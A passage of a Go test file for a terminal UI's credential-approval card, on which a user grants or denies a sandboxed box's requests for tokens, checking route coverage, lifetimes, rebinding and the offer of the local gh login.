package tui

import (
	"errors"
	"fmt"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	tea "charm.land/bubbletea/v2"
	"github.com/discobox-ai/discobox/cli/internal/lifetime"
	"github.com/discobox-ai/discobox/cli/internal/requestrole"
	"github.com/discobox-ai/discobox/pkg/agentcreds"
	"github.com/discobox-ai/discobox/pkg/secretroute"
)

func TestApprovalBindingReadFailureStillAllowsDenyOrNewCredential(t *testing.T) {
	for _, chooseNew := range []bool{false, true} {
		t.Run(strconv.FormatBool(chooseNew), func(t *testing.T) {
			m, ds := sourceWithRequest(t)
			ds.bindingsErr = errors.New("bindings unavailable")
			openApproval(t, m, "sec_gh")
			answerApproval(t, m, "accept")
			if !onRequestCard(m) || len(ds.approvals) != 0 || !strings.Contains(plainFrame(m), "Cannot preview existing bindings") {
				t.Fatal("saved credential approval was not blocked with an explanation")
			}
			if !chooseNew {
				answerApproval(t, m, "deny")
				if len(ds.denials) != 1 {
					t.Fatal("binding read failure blocked denial")
				}
				return
			}
			selectApprovalCredential(t, m, "new")
			m.dialog.form.set("value", fakeGitHubToken)
			m.dialog.form.moveTo(2)
			send(t, m, keyPress("enter"))
			answerApproval(t, m, "accept")
			if len(ds.createdSecrets) != 1 || len(ds.approvals) != 1 {
				t.Fatalf("binding read failure blocked new credential approval: %s, created %d, approvals %d", describe(m.dialog), len(ds.createdSecrets), len(ds.approvals))
			}
		})
	}
}

// The approval card shows routes, binding effects, and all consent controls.

// onRequestCard reports whether the credential approval card is open.
func onRequestCard(m *Model) bool {
	return m.dialog != nil && m.dialog.title == "Credential request" && m.dialog.titleRight == "approval"
}

// onStep is whether the step whose corner reads name is up.
func onStep(m *Model, name string) bool {
	return m.dialog != nil && m.dialog.titleRight == name
}

func grantFor(t *testing.T, m *Model, ttl time.Duration) {
	t.Helper()
	m.dialog.form.choose("ttl", lifetime.Label(ttl))
	answerApproval(t, m, "accept")
}

func openApproval(t *testing.T, m *Model, id string) {
	t.Helper()
	send(t, m, keyPress("tab"), keyPress(credentialsKey))
	if !onRequestCard(m) {
		t.Fatalf("dialog = %s, want the approval card", describe(m.dialog))
	}
	selectApprovalCredential(t, m, id)
}

func selectApprovalCredential(t *testing.T, m *Model, id string) {
	t.Helper()
	if id == "new" {
		readRequestEnd(t, m, "pgdown")
		for i, row := range m.dialog.form.rows {
			if row.key == "new" {
				m.dialog.formActionAt = -1
				m.dialog.form.moveTo(i)
				send(t, m, keyPress("enter"))
				return
			}
		}
		t.Fatal("new credential row missing")
	}
	m.dialog.form.choose("credential", id)
	if m.dialog.form.chosen("credential") != id {
		t.Fatalf("credential %q is unavailable", id)
	}
}

func toggleApprovalAdvanced(t *testing.T, m *Model) {
	t.Helper()
	readRequestEnd(t, m, "pgdown")
	for i, row := range m.dialog.form.rows {
		if row.key == "advanced" {
			m.dialog.formActionAt = -1
			m.dialog.form.moveTo(i)
			send(t, m, keyPress("enter"))
			if m.dialog.form.listing {
				t.Fatal("Advanced Options opened a picker")
			}
			return
		}
	}
	t.Fatal("Advanced Options row missing")
}

func TestAdvancedOptionsToggleKeepsTheDecision(t *testing.T) {
	m, ds := sourceWithRequest(t)
	openApproval(t, m, "sec_gh")
	readRequestEnd(t, m, "pgdown")
	x, y := at(t, m, "Advanced Options")
	tap(t, m, x+1, y)
	if !strings.Contains(plainFrame(m), "Hide") || m.dialog.form.listing {
		t.Fatal("click did not expand Advanced Options in place")
	}
	m.dialog.form.choose("use-scope", "hosts")
	toggleApprovalAdvanced(t, m)
	if m.dialog.form.chosen("use-scope") != "hosts" {
		t.Fatal("hiding Advanced Options cleared the selected scope")
	}
	text := plainFrame(m)
	if !strings.Contains(text, "Show") || strings.Contains(text, "Route scope") {
		t.Fatalf("advanced rows did not collapse: %s", text)
	}
	if len(ds.approvals) != 0 {
		t.Fatal("toggling options sent an approval")
	}
}

// fakeGitHubToken has a classic GitHub token's shape, ghp_ and 36 of alnum,
// and is assembled so no literal in the tree looks like a credential.
var fakeGitHubToken = "ghp_" + strings.Repeat("A1b2", 9)

func ghRoute(paths ...string) secretroute.Route {
	return secretroute.Route{Hosts: []string{"api.github.com"}, Methods: []string{"GET"}, Paths: paths}
}

// Every credential can be selected, and only one that covers the request can
// be accepted.
func TestApprovalAcceptsOnlyCompatibleCredentials(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	ds.projectSecrets = append(ds.projectSecrets, Secret{ID: "sec_none", Name: "unrouted"})
	openApproval(t, m, "sec_gh")
	for _, id := range []string{"sec_openai", "sec_none"} {
		selectApprovalCredential(t, m, id)
		if dialogText(m); m.dialog.formActions[0].enabled {
			t.Fatalf("incompatible credential %q can be accepted", id)
		}
	}
}

// A request for GitHub alone offers this machine's gh login when gh is logged
// in, with the cursor on it when no saved secret can answer. Chosen, it is the
// new credential card filled in to run gh auth token, stored with that command.
func TestApprovalOffersTheGHLoginForAGitHubRequest(t *testing.T) {
	t.Parallel()
	for _, loggedIn := range []bool{true, false} {
		t.Run(strconv.FormatBool(loggedIn), func(t *testing.T) {
			t.Parallel()
			m, ds := sourceWithRequest(t)
			ds.projectSecrets = ds.projectSecrets[1:]
			ds.ghLogin = loggedIn
			send(t, m, keyPress("tab"), keyPress(credentialsKey))
			if !onRequestCard(m) {
				t.Fatalf("dialog = %s, want the approval card", describe(m.dialog))
			}
			f := m.dialog.form
			at := slices.IndexFunc(f.rows, func(r formRow) bool { return r.key == "gh" })
			if (at >= 0) != loggedIn {
				t.Fatalf("gh row at %d, want it offered = %v", at, loggedIn)
			}
			if !loggedIn {
				if !strings.Contains(plainFrame(m), "New credential") {
					t.Fatal("new credential row missing without gh")
				}
				return
			}
			if f.cursor != at || !strings.Contains(plainFrame(m), "Use this machine's gh login (gh auth token)") {
				t.Fatalf("cursor on row %d, want the gh login (%d) drawn and chosen", f.cursor, at)
			}
			readRequestEnd(t, m, "pgdown")
			m.dialog.formActionAt = -1
			m.dialog.form.moveTo(at)
			send(t, m, keyPress("enter"))
			nf := m.dialog.form
			if !onStep(m, "new credential") || nf.chosen("source") != "command" || nf.value("command") != "gh auth token --hostname github.com" || nf.value("name") != "GitHub (gh)" {
				t.Fatalf("dialog = %s, want the new credential card filled in for gh", describe(m.dialog))
			}
			send(t, m, keyPress("enter"))
			if !onRequestCard(m) || m.dialog.form.chosen("credential") != "new" {
				t.Fatalf("dialog = %s, want the approval card with the gh credential chosen", describe(m.dialog))
			}
			grantFor(t, m, time.Hour)
			if len(ds.createdSecrets) != 1 || strings.Join(ds.createdSecrets[0].RefreshCommand, " ") != "gh auth token --hostname github.com" {
				t.Fatalf("stored = %#v, want the gh command", ds.createdSecrets)
			}
		})
	}
}

// The gh login is offered only where a github.com token answers the whole
// request, and gh is not asked otherwise.
func TestTheGHLoginIsNotOfferedBeyondGitHub(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	ds.ghLogin = true
	req := waitingRequest()
	req.Use.Routes = append(req.Use.Routes, secretroute.Route{Hosts: []string{"api.openai.com"}})
	ds.requests = []CredentialRequest{req}
	send(t, m, tickMsg{}, keyPress("tab"), keyPress(credentialsKey))
	if !onRequestCard(m) {
		t.Fatalf("dialog = %s, want the approval card", describe(m.dialog))
	}
	if slices.ContainsFunc(m.dialog.form.rows, func(r formRow) bool { return r.key == "gh" }) || ds.ghChecks != 0 {
		t.Fatalf("gh asked %d times; want no gh login for a request beyond GitHub", ds.ghChecks)
	}
	for _, hosts := range [][]string{{"github.com", "API.github.com"}, {"github.com"}} {
		req.Use.Routes = []secretroute.Route{{Hosts: hosts}}
		if !asksOnlyGitHub(req) {
			t.Fatalf("%v: want it GitHub's", hosts)
		}
	}
	for _, hosts := range [][]string{{"*.github.com"}, {"github.com", "gitlab.com"}, nil} {
		req.Use.Routes = []secretroute.Route{{Hosts: hosts}}
		if asksOnlyGitHub(req) {
			t.Fatalf("%v: want it not GitHub's alone", hosts)
		}
	}
}

// Pasting a value for a GitHub request says where to make the token, whole
// on an 80-column window.
func TestPastingForAGitHubRequestSaysWhichToken(t *testing.T) {
	t.Parallel()
	m, _ := sourceWithRequest(t)
	send(t, m, sizeMsg(80, 24))
	openApproval(t, m, "new")
	text := strings.Join(strings.Fields(plainFrame(m)), " ")
	for _, want := range []string{"github.com/settings/personal-access-tokens/new", "fine-grained", "asked for"} {
		if !strings.Contains(text, want) {
			t.Fatalf("card = %q, want %q", text, want)
		}
	}
}

// A refresh request renews a secret it names: gh is not asked about it.
func TestARefreshRequestDoesNotAskGH(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	ds.ghLogin = true
	m.openCredentialRequest(CredentialRequest{ID: "sreq_r", Refresh: &RefreshAsk{}, Use: waitingRequest().Use})()
	if ds.ghChecks != 0 {
		t.Fatalf("gh asked %d times for a refresh request", ds.ghChecks)
	}
}

// The card offers new credential entry even when no saved credential fits.
func TestApprovalOffersNewCredentialWhenNothingFits(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	ds.projectSecrets = ds.projectSecrets[1:]
	openApproval(t, m, "new")
	if !onStep(m, "new credential") || len(ds.approvals) != 0 {
		t.Fatal("new credential entry did not open")
	}
}

// Routes covered only in part are not covered: a secret for one of the hosts
// asked for cannot answer a request for both.
func TestASecretCoveringPartOfTheRequestCannotAnswer(t *testing.T) {
	t.Parallel()
	s := Secret{Routes: []secretroute.Route{{Hosts: []string{"api.github.com"}}}}
	req := waitingRequest()
	req.Use.Routes = append(req.Use.Routes, secretroute.Route{Hosts: []string{"github.com"}, Paths: []string{"/o/r.git/**"}})
	got := uncovered(s, req)
	if len(got) != 1 || got[0].Hosts[0] != "github.com" {
		t.Fatalf("uncovered = %v, want the github.com route alone", got)
	}
	s.Routes = append(s.Routes, secretroute.Route{Hosts: []string{"github.com"}})
	if got := uncovered(s, req); got != nil {
		t.Fatalf("uncovered = %v, want none once both hosts are covered", got)
	}
	s.RouteConstraints = [][]secretroute.Route{{{Hosts: []string{"api.github.com"}}}}
	if got := uncovered(s, req); len(got) != 1 {
		t.Fatalf("uncovered = %v, want a constraint list to count as much as the routes", got)
	}
}

// The summary sends every part at once at the lifetime selected up front.
func TestTheSummaryAcceptsEveryPart(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	req := waitingRequest()
	req.Delegate = &RequestPart{Routes: []secretroute.Route{ghRoute("/repos/**")}}
	ds.requests = []CredentialRequest{req}
	send(t, m, tickMsg{})

	openApproval(t, m, "sec_gh")
	text := plainFrame(m)
	for _, want := range []string{"Access for this box", "Access for its workers", "[ Accept ]", "[ Deny ]"} {
		if !strings.Contains(text, want) {
			t.Fatalf("summary = %q, want %q", text, want)
		}
	}
	grantFor(t, m, lifetime.Day)
	if len(ds.approvals) != 1 {
		t.Fatalf("approvals = %#v, want one", ds.approvals)
	}
	got := ds.approvals[0]
	if got.Use != PartApprove || got.Delegate != PartApprove || got.UseScope != "routes" || got.DelegateScope != "routes" ||
		got.TTLSeconds != int64(lifetime.Day/time.Second) || got.SecretID != "sec_gh" || got.UseAs != "replace" {
		t.Fatalf("approval = %#v, want both parts on their routes for a day", got)
	}
}

// Deny on the summary denies the request; nothing is approved, and how long
// is never asked.
func TestTheSummaryDeniesEveryPart(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	openApproval(t, m, "sec_gh")
	answerApproval(t, m, "deny")
	if len(ds.denials) != 1 || len(ds.approvals) != 0 {
		t.Fatalf("denials = %v approvals = %v, want the request denied", ds.denials, ds.approvals)
	}
}

// Both parts' formatted route tables are visible before consent.
func TestApprovalShowsBothPartsRoutes(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	req := waitingRequest()
	req.Use.Routes = []secretroute.Route{ghRoute("/user/repos"), {Hosts: []string{"github.com"}, Methods: []string{"POST"}, Paths: []string{"/o/r.git/git-receive-pack"}}}
	req.Delegate = &RequestPart{Routes: []secretroute.Route{ghRoute("/repos/o/r/pulls")}}
	ds.projectSecrets[0].Routes = append(ds.projectSecrets[0].Routes, secretroute.Route{Hosts: []string{"github.com"}})
	ds.requests = []CredentialRequest{req}
	send(t, m, tickMsg{})

	openApproval(t, m, "sec_gh")
	readRequestEnd(t, m, "pgdown")
	text := strings.Join(m.dialog.sectionLines(newStyles(false), 120), "\n")
	for _, route := range []string{"/user/repos", "git-receive-pack", "/repos/o/r/pulls"} {
		if !strings.Contains(text, route) {
			t.Fatalf("approval card omits %q: %s", route, text)
		}
	}
}

// The summary says, under each part's line, whether approving it adds to
// the rules the box holds or replaces them (PR #1177 review): the use part as
// it will be granted, marked when that differs from the ask, and the
// delegate part, which always replaces the box's delegation.
func TestTheSummarySaysWhetherEachPartAddsOrReplaces(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct {
		name string
		add  bool
		want []string
	}{
		{"replace", false, []string{"replaces any existing rules for “GitHub token”", "replaces its workers' rules for GitHub token"}},
		{"add", true, []string{"adds these routes alongside the existing rules", "replaces its workers' rules for GitHub token"}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			m, ds := sourceWithRequest(t)
			req := waitingRequest()
			req.Use.Add = tc.add
			req.Delegate = &RequestPart{Routes: []secretroute.Route{ghRoute("/repos/**")}}
			ds.requests = []CredentialRequest{req}
			send(t, m, tickMsg{})
			openApproval(t, m, "sec_gh")
			text := plainFrame(m)
			for _, want := range tc.want {
				if !strings.Contains(text, want) {
					t.Fatalf("summary = %q, want %q", text, want)
				}
			}
			if strings.Contains(text, "edited from the ask") {
				t.Fatalf("summary = %q, marks the ask as edited", text)
			}
		})
	}
}

// The approval previews the binding consequences for both parts.
func TestApprovalShowsWhatEachPartReplaces(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct {
		name     string
		held     []SecretBinding
		use, del bool
	}{
		{"nothing held", nil, false, false},
		{"a delegation held", []SecretBinding{{ID: "sbd_lead", SecretID: "sec_gh", SecretName: "GitHub token", TargetKind: BindingSandbox, TargetID: "sbx_one", Delegate: true}}, false, true},
		{"a use held elsewhere", []SecretBinding{{ID: "sbd_use", SecretID: "sec_gh", SecretName: "GitHub token", TargetKind: BindingSandbox, TargetID: "sbx_one", Use: true, EnvVar: "GITHUB_TOKEN"}}, true, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			m, ds := sourceWithRequest(t)
			req := waitingRequest()
			req.Delegate = &RequestPart{Routes: []secretroute.Route{ghRoute("/repos/**")}}
			ds.requests = []CredentialRequest{req}
			ds.projectBindings = tc.held
			send(t, m, tickMsg{})
			openApproval(t, m, "sec_gh")
			plainFrame(m)
			text := strings.Join(m.dialog.sectionLines(newStyles(false), 120), "\n")
			for want, present := range map[string]bool{
				"this replaces":  tc.use || tc.del,
				"the delegation": tc.del,
				"GITHUB_TOKEN":   tc.use,
			} {
				if strings.Contains(text, want) != present {
					t.Fatalf("approval has %q = %v: %s", want, !present, text)
				}
			}
		})
	}
}

// Advanced lets each part keep its own decision and scope.
func TestAdvancedAnswersEachPartWithItsOwnScope(t *testing.T) {
	for _, tc := range []struct {
		name               string
		use, delegate      string
		modify             string
		wantUse, wantScope string
	}{
		{"use on its hosts, workers denied", "accept", "deny", "hosts", PartApprove, "hosts"},
		{"use anywhere, workers approved", "accept", "accept", "anywhere", PartApprove, "anywhere"},
		{"use denied, workers approved", "deny", "accept", "", PartDeny, ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			m, ds := sourceWithRequest(t)
			req := waitingRequest()
			req.Use.Roles = nil
			req.Delegate = &RequestPart{Routes: []secretroute.Route{ghRoute("/repos/**")}}
			ds.requests = []CredentialRequest{req}
			send(t, m, tickMsg{})
			openApproval(t, m, "sec_gh")
			f := m.dialog.form
			toggleApprovalAdvanced(t, m)
			if tc.modify != "" {
				f.choose("use-scope", tc.modify)
			}
			if tc.use == "deny" {
				f.choose("use-decision", PartDeny)
			}
			if tc.delegate == "deny" {
				f.choose("delegate-decision", PartDeny)
			}
			answerApproval(t, m, "accept")
			if len(ds.approvals) != 1 {
				t.Fatalf("approvals = %#v, want one answer for both parts", ds.approvals)
			}
			got := ds.approvals[0]
			if got.Use != tc.wantUse || got.UseScope != tc.wantScope {
				t.Fatalf("use = %q/%q, want %q/%q", got.Use, got.UseScope, tc.wantUse, tc.wantScope)
			}
			if wantDelegate := map[string]string{"accept": PartApprove, "deny": PartDeny}[tc.delegate]; got.Delegate != wantDelegate {
				t.Fatalf("delegate = %q, want %q", got.Delegate, wantDelegate)
			}
		})
	}
}

// A part's card shows the roles it asked for, as the discobox's words, and
// says they no longer describe the routes once those are changed.
func TestAPartCardShowsItsRolesAndWhenTheyNoLongerApply(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	r := waitingRequest()
	r.Use.Roles = append(r.Use.Roles, requestrole.Role{
		Name: "github-triage", Description: "Triage worker: read and comment.",
		Args: []map[string]string{{"owner": "o", "repo": "r"}}, Routes: r.Use.Routes,
	})
	ds.requests = []CredentialRequest{r}
	send(t, m, tickMsg{})
	openApproval(t, m, "sec_gh")
	text := plainFrame(m)
	for _, want := range []string{"the roles it asked for · the discobox's words", "github-triage", "Triage worker: read and comment."} {
		if !strings.Contains(text, want) {
			t.Fatalf("card = %q, want %q", text, want)
		}
	}
	if strings.Contains(text, "not the routes above") {
		t.Fatal("roles disowned while the routes are the ones asked for")
	}
	toggleApprovalAdvanced(t, m)
	m.dialog.form.choose("use-scope", "anywhere")
	plainFrame(m)
	if !strings.Contains(strings.Join(m.dialog.sectionLines(newStyles(false), 120), "\n"), "These roles describe the request.") {
		t.Fatalf("card = %q, want the roles disowned once the routes change", plainFrame(m))
	}
}

// Edited routes parse a line at a time; a line that does not parse is named.
func TestEditedRoutesParseOrNameTheLine(t *testing.T) {
	t.Parallel()
	text := routesForEditor([]secretroute.Route{ghRoute("/a")}, "its own use", "github")
	routes, err := parseRoutes(text)
	if err != nil || len(routes) != 1 || secretroute.Format(routes[0]) != secretroute.Format(ghRoute("/a")) {
		t.Fatalf("round trip = %v, %v", routes, err)
	}
	_, err = parseRoutes(text + "POST api.github.com/x graphql=bogus:\n")
	if err == nil || !strings.HasPrefix(err.Error(), "line ") {
		t.Fatalf("err = %v, want the line that does not parse named", err)
	}
	if routes, err := parseRoutes("# only comments\n\n"); err != nil || len(routes) != 0 {
		t.Fatalf("an emptied file = %v, %v, want no routes and no error", routes, err)
	}
}

// Routes edited for a part are sent as that part's, with the routes scope.
func TestEditedRoutesAreSentAsThePartsOwn(t *testing.T) {
	t.Parallel()
	req := waitingRequest()
	edited := []secretroute.Route{ghRoute("/only")}
	ans := requestAnswer{secret: Secret{ID: "sec_gh"}, use: PartApprove, useChoice: partChoice{scope: "edited", routes: edited}}
	got := ans.approval(req)
	if got.UseScope != "routes" || len(got.UseRoutes) != 1 || secretroute.Format(got.UseRoutes[0]) != secretroute.Format(edited[0]) {
		t.Fatalf("approval = %#v, want the edited routes under the routes scope", got)
	}
	ans.useChoice = partChoice{scope: "hosts"}
	if got := ans.approval(req); got.UseScope != "hosts" || got.UseRoutes != nil {
		t.Fatalf("approval = %#v, want the hosts scope and no routes", got)
	}
}

// How long opens on what the box asked for, or an hour; a saved credential's
// limit greys the longer choices with the reason, and a custom value over it,
// or one that is not a lifetime, is refused.
func TestHowLongDefaultsLimitsAndRefusals(t *testing.T) {
	for _, asked := range []time.Duration{0, time.Nanosecond, 72 * time.Hour} {
		m, ds := sourceWithRequest(t)
		req := waitingRequest()
		req.AskedTTL = asked
		ds.requests = []CredentialRequest{req}
		send(t, m, tickMsg{})
		openApproval(t, m, "sec_gh")
		if got := m.dialog.form.chosen("ttl"); got != lifetime.Label(defaultRequestTTL(req)) {
			t.Fatalf("default lifetime %q, asked %v", got, asked)
		}
		answerApproval(t, m, "accept")
		if len(ds.approvals) != 1 || ds.approvals[0].TTLSeconds != lifetime.Seconds(defaultRequestTTL(req)) {
			t.Fatalf("approvals: %+v", ds.approvals)
		}
	}
	m, ds := sourceWithRequest(t)
	ds.projectSecrets[0].MaxTTL = lifetime.Day
	openApproval(t, m, "sec_gh")
	f := m.dialog.form
	f.choose("ttl", "1 week")
	answerApproval(t, m, "accept")
	if len(ds.approvals) != 0 || m.dialog.formActions[0].enabled {
		t.Fatal("over-limit preset accepted")
	}
	f.choose("ttl", "custom")
	for _, typed := range []string{"fortnight", "2d"} {
		f.set("custom-ttl", typed)
		answerApproval(t, m, "accept")
		if len(ds.approvals) != 0 || m.dialog.formActions[0].enabled {
			t.Fatal("invalid custom lifetime accepted")
		}
	}
	f.set("custom-ttl", "12h")
	answerApproval(t, m, "accept")
	if len(ds.approvals) != 1 || ds.approvals[0].TTLSeconds != 12*3600 {
		t.Fatalf("approvals: %+v", ds.approvals)
	}
}

// Esc on how long goes back to the card that decided, and nothing is sent.
func TestEscOnHowLongGoesBackToTheDecision(t *testing.T) {
	m, ds := sourceWithRequest(t)
	openApproval(t, m, "sec_gh")
	f := m.dialog.form
	readRequestEnd(t, m, "pgdown")
	f.moveTo(1)
	send(t, m, keyPress("enter"))
	if !f.listing {
		t.Fatal("lifetime picker did not open")
	}
	send(t, m, keyPress("down"), keyPress("esc"))
	if !onRequestCard(m) || f.listing || f.chosen("ttl") != "1 hour" || len(ds.approvals) != 0 {
		t.Fatal("canceling the picker changed the pending approval")
	}
}

// The consent preview shows what the approval replaces at the selected lifetime.
func TestHowLongSaysWhatTheApprovalReplaces(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	ds.heldGrants = []HeldGrant{{BindingID: "sbd_base", SecretID: "sec_old", SecretName: "old token", From: BindingProject}}
	openApproval(t, m, "sec_gh")
	readRequestEnd(t, m, "pgdown")
	text := plainFrame(m)
	for _, want := range []string{"this replaces", "“old token” in GH_TOKEN, from its project — is set aside for 1 hour", "api.github.com"} {
		if !strings.Contains(text, want) {
			t.Fatalf("how long = %q, want %q", text, want)
		}
	}
}

// rebindSource is a request whose variable the box's own binding holds with
// one secret, and another saved secret that covers it, with the box's
// bindings of the old secret: the one holding the variable and an addition.
func rebindSource(t *testing.T, holder SecretBinding) (*Model, *fakeSource) {
	t.Helper()
	m, ds := sourceWithRequest(t)
	ds.heldGrants = []HeldGrant{{BindingID: holder.ID, SecretID: "sec_gh", SecretName: "GitHub token", From: BindingSandbox}}
	ds.projectSecrets = append(ds.projectSecrets, Secret{ID: "sec_gh2", Name: "team github", Routes: []secretroute.Route{{Hosts: []string{"api.github.com"}}}})
	holder.SecretID, holder.TargetKind, holder.TargetID, holder.Use, holder.EnvVar = "sec_gh", BindingSandbox, "sbx_one", true, "GH_TOKEN"
	ds.projectBindings = append(ds.projectBindings, holder,
		SecretBinding{ID: "sbd_added", SecretID: "sec_gh", TargetKind: BindingSandbox, TargetID: "sbx_one", Use: true, Adds: true, EnvVar: "GH_TOKEN"},
		SecretBinding{ID: "sbd_child", SecretID: "sec_gh", TargetKind: BindingSandbox, TargetID: "sbx_two", Use: true, EnvVar: "GH_TOKEN", ParentID: holder.ID})
	return m, ds
}

// approvalCardText is the approval card's sections as text, whatever is scrolled
// into view.
func approvalCardText(m *Model) string {
	plainFrame(m) // the card refreshes its sections as it is drawn
	var out []string
	for _, s := range m.dialog.sections {
		out = append(out, s.label)
		for _, l := range s.lines {
			out = append(out, l.text)
		}
		for _, f := range s.fields {
			out = append(out, f.label+": "+f.value)
		}
	}
	return strings.Join(out, "\n")
}

// Another saved secret answers a variable the box's own binding holds: the
// card says the variable is rebound from one to the other, what the old
// binding loses and keeps, both secrets' routes and the sentinel, and the
// approval names the binding it showed (ADR 26-11-19-927 §6). A new
// credential is not offered over it, since its shape is unknown until saved.
func TestAnotherSecretRebindsAVariableTheBoxHolds(t *testing.T) {
	t.Parallel()
	m, ds := rebindSource(t, SecretBinding{ID: "sbd_own", Delegate: true})
	openApproval(t, m, "sec_gh2")
	for _, row := range m.dialog.form.rows {
		if row.key == "new" {
			t.Fatal("a new credential was offered for a variable the box holds")
		}
	}
	text := approvalCardText(m)
	for _, want := range []string{"GH_TOKEN moves from “GitHub token” to “team github”", "sbd_own — loses its use in GH_TOKEN",
		"the addition sbd_added of “GitHub token” — goes", "keeps its delegation of “GitHub token”, and the 1 binding handed on under it", "“team github” may be sent to"} {
		if !strings.Contains(text, want) {
			t.Fatalf("card = %q, want %q", text, want)
		}
	}
	readRequestEnd(t, m, "pgdown")
	grantFor(t, m, time.Hour)
	if len(ds.approvals) != 1 || ds.approvals[0].Replaces != "sbd_own" || ds.approvals[0].SecretID != "sec_gh2" || ds.approvals[0].UseAs != "replace" {
		t.Fatalf("approvals = %#v, want team github replacing sbd_own", ds.approvals)
	}
}

// A variable a harness config's binding delivers, with the box's own
// addition stacked on it, holds no binding of the box's to rebind from: no
// other secret is accepted, as the server would refuse it.
func TestAnInheritedVariableWithAnOwnAdditionOffersNoRebind(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	ds.heldGrants = []HeldGrant{
		{BindingID: "sbd_config", SecretID: "sec_gh", SecretName: "GitHub token", From: BindingHarnessConfig},
		{BindingID: "sbd_added", SecretID: "sec_gh", SecretName: "GitHub token", From: BindingSandbox, Adds: true},
	}
	ds.projectSecrets = append(ds.projectSecrets, Secret{ID: "sec_gh2", Name: "team github", Routes: []secretroute.Route{{Hosts: []string{"api.github.com"}}}})
	openApproval(t, m, "sec_gh2")
	if dialogText(m); m.dialog.formActions[0].enabled {
		t.Fatal("another credential can be accepted over an inherited variable with the box's own addition")
	}
}

// The secret holding the variable is approved with nothing to replace.
func TestTheHoldingSecretReplacesNothing(t *testing.T) {
	t.Parallel()
	m, ds := rebindSource(t, SecretBinding{ID: "sbd_own"})
	openApproval(t, m, "sec_gh")
	if strings.Contains(approvalCardText(m), "this rebinds") {
		t.Fatalf("card = %q, want no rebind", approvalCardText(m))
	}
	readRequestEnd(t, m, "pgdown")
	grantFor(t, m, time.Hour)
	if len(ds.approvals) != 1 || ds.approvals[0].Replaces != "" {
		t.Fatalf("approvals = %#v, want nothing replaced", ds.approvals)
	}
}

// A binding an approval may not rebind — handed on under a delegation, or
// handing over the value itself — keeps Accept off, says why and how to
// rebind it directly, and nothing is sent.
func TestARebindAnApprovalMayNotMakeSaysHowToDoItDirectly(t *testing.T) {
	t.Parallel()
	for name, holder := range map[string]SecretBinding{
		"delegated": {ID: "sbd_own", ParentID: "sbd_lead"},
		"raw":       {ID: "sbd_own", RawDelivery: "env"},
	} {
		t.Run(name, func(t *testing.T) {
			m, ds := rebindSource(t, holder)
			openApproval(t, m, "sec_gh2")
			if text := approvalCardText(m); !strings.Contains(text, "--replaces sbd_own") || m.dialog.formActions[0].enabled {
				t.Fatalf("card = %q, accept enabled %v; want Accept off and admin binding create --replaces", text, m.dialog.formActions[0].enabled)
			}
			if len(ds.approvals) != 0 {
				t.Fatalf("approvals = %#v, want none", ds.approvals)
			}
		})
	}
}

// An addition asked with a secret other than the one delivering the variable
// from its project is granted as a replacement, and the steps say so.
func TestAnAdditionWithAnotherSecretIsGrantedAsAReplacement(t *testing.T) {
	t.Parallel()
	ds := newFakeSource(testSandboxes()...)
	req := waitingRequest()
	req.Use.Add = true
	ds.requests = []CredentialRequest{req}
	ds.projectSecrets = []Secret{{ID: "sec_gh", Name: "GitHub token", Routes: []secretroute.Route{{Hosts: []string{"api.github.com"}}}}}
	ds.heldGrants = []HeldGrant{{BindingID: "sbd_base", SecretID: "sec_base", SecretName: "base token", From: BindingProject}}
	m := newTestModel(t, ds)
	openApproval(t, m, "sec_gh")
	if !strings.Contains(plainFrame(m), "replaces any existing rules for “GitHub token”") {
		t.Fatalf("summary = %q, want it to say the addition is granted as a replacement", plainFrame(m))
	}
	grantFor(t, m, time.Hour)
	if len(ds.approvals) != 1 || ds.approvals[0].UseAs != "replace" {
		t.Fatalf("approvals = %#v, want a replacement", ds.approvals)
	}

	ds2 := newFakeSource(testSandboxes()...)
	ds2.requests = []CredentialRequest{req}
	ds2.projectSecrets = ds.projectSecrets
	ds2.heldGrants = []HeldGrant{{BindingID: "sbd_base", SecretID: "sec_gh", SecretName: "GitHub token", From: BindingProject}}
	m2 := newTestModel(t, ds2)
	openApproval(t, m2, "sec_gh")
	grantFor(t, m2, time.Hour)
	if len(ds2.approvals) != 1 || ds2.approvals[0].UseAs != "add" {
		t.Fatalf("approvals = %#v, want the addition asked for", ds2.approvals)
	}
}

// A new credential is stored with the request's hosts as its routes, the
// value typed, no format unless one was chosen, then approved with it.
func TestANewCredentialIsStoredOnItsHostsAndApproved(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	openApproval(t, m, "new")
	if !onStep(m, "new credential") {
		t.Fatalf("dialog = %s, want the new credential", describe(m.dialog))
	}
	if got := m.dialog.form.value("name"); got != "github" {
		t.Fatalf("name = %q, want the one asked for", got)
	}
	m.dialog.form.set("value", fakeGitHubToken)
	if got := m.dialog.form.rows[4].show(m.dialog.form); got != "ghp_{alnum:36}" || !m.dialog.form.rows[4].dim(m.dialog.form) {
		t.Fatalf("sentinel row = %q, want the format read from the value, quietly", got)
	}
	m.dialog.form.moveTo(2)
	send(t, m, keyPress("enter"))
	if text := plainFrame(m); !strings.Contains(text, "stored for") || !strings.Contains(text, "api.github.com") {
		t.Fatalf("how long = %q, want the hosts the new credential is stored for", text)
	}
	answerApproval(t, m, "accept")
	if len(ds.createdSecrets) != 1 || len(ds.approvals) != 1 {
		t.Fatalf("created = %v approvals = %v, want one of each", ds.createdSecrets, ds.approvals)
	}
	got := ds.createdSecrets[0]
	if got.Name != "github" || got.Value.Token != fakeGitHubToken || got.Format != "" ||
